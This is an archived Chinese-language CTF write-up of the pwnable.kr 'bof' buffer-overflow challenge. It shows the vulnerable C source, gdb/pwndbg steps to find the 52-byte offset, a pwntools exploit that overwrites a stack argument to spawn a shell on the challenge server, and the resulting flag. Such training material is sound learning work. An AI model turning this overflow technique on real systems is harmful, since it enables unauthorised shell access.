---
title: '[pwnable.kr] bof'
author: OneShell
blog_name: OneShell
blog_url: https://oneshell.top/
source_url: https://oneshell.top/2023/09/14/%5Bpwnable%5D%20bof
published_at: '2023-09-13'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags: []
summary: 'Nana told me that buffer overflow is one of the most common software vulnerability. Is that true? Download : http://pwnable.kr/bin/bofDownload
  : http://pwnable....'
license: 版权归原作者所有
content_hash: sha256:592390b5e36760706de2e0bb5c03000dbd6d3f99a36eac7c01aeb35040482bfd
---

> **原文标题**：[pwnable.kr] bof
> **作者 / 博客**：OneShell（[OneShell](https://oneshell.top/)）
> **原文链接**：<https://oneshell.top/2023/09/14/%5Bpwnable%5D%20bof>
> **发布日期**：2023-09-13 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> Nana told me that buffer overflow is one of the most common software vulnerability.
>
> Is that true?
>
> Download : <http://pwnable.kr/bin/bof>
> Download : <http://pwnable.kr/bin/bof.c>
>
> Running at : nc pwnable.kr 9000

终于到了溢出类的题目了，一道很简单的缓冲区溢出，覆盖变量为指定值。

```c
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
void func(int key){
	char overflowme[32];
	printf("overflow me : ");
	gets(overflowme);	// smash me!
	if(key == 0xcafebabe){
		system("/bin/sh");
	}
	else{
		printf("Nah..\n");
	}
}
int main(int argc, char* argv[]){
	func(0xdeadbeef);
	return 0;
}
```

**方法1 根据两个变量起始地址差距计算**

1. 定位输入字符串的起始地址为：0xffffd1fc

   ```
     0x5655564c <func+32>    mov    dword ptr [esp], eax
   ► 0x5655564f <func+35>    call   gets                    <gets>
          arg[0]: 0xffffd1fc ◂— 9 /* '\t' */
          arg[1]: 0x20
          arg[2]: 0x0
          arg[3]: 0xffffd3cc ◂— 0x20 /* ' ' */
   ```
2. 定位key比较时，key所在的地址：0xffffd228 + 8 = 0xffffd230

```
► 0x56555654 <func+40>    cmp    dword ptr [ebp + 8], 0xcafebabe
```

所以如果想要覆盖到key的话，需要先填充0xffffd230 - 0xffffd1fc = 0x34个字节；

**方法2 gdb查看内存布局**

调试的时候随便输入一个字符串例如AAAA，然后查看栈内存中AAAA和0xdeadbeef的距离

```
pwndbg> x/50wx $esp
0xffffd1e0:     0xffffd1fc      0x00000020      0x00000000      0xffffd3cc
0xffffd1f0:     0x00000000      0x00000000      0x01000000      0x41414141
0xffffd200:     0xf7fc4500      0x00000000      0xf7c184be      0xf7e2a054
0xffffd210:     0xf7fbe4a0      0xf7fd6f80      0xf7c184be      0xc823bd00
0xffffd220:     0xffffd260      0xf7fbe66c      0xffffd248      0x5655569f
0xffffd230:     0xdeadbeef      0x00000000      0xf7e2a000      0xf7d20ecb
```

或者使用gdb的find命令，在指定栈内存范围内搜索字符串起始地址和key地址：

```
pwndbg> find $esp, $esp + 200, "AAAA"
0xffffd1fc
1 pattern found.
pwndbg> find $esp, $esp + 200, 0xdeadbeef
0xffffd230
1 pattern found.
```

0xffffd230 - 0xffffd1fc = 0x34

**方法3 常识**

x86情况下，ebp存放上一个栈帧的ebp，ebp + 4是存放的返回地址，ebp + 8是第一个参数的地址、ebp + 12是第二个参数的地址，依次。key是第一个参数。

## exp

那么逻辑就比较清晰了

```
python3 -c "import sys; sys.stdout.buffer.write(b'A' * 52 + b'\xbe\xba\xfe\xca')" > ./payload
```

```python
from pwn import *
payload = b'A' * 52 + b'\xbe\xba\xfe\xca'
conn = remote('pwnable.kr', 9000)
conn.sendline(payload)
conn.interactive()
```

```
$ python3 exp.py
[+] Opening connection to pwnable.kr on port 9000: Done
[*] Switching to interactive mode
$ ls
bof
bof.c
flag
log
super.pl
$ cat flag
daddy, I just pwned a buFFer :)
$
```

## 知识点小结

1. gdb搜索内存

使用命令find来搜索内存中特定的值，语法如下：

```
find start_address, end_address, value
```

如果要搜索整个内存空间，使用0和-1作为起始地址和结束地址。

2. x86下32为的内存空间布局
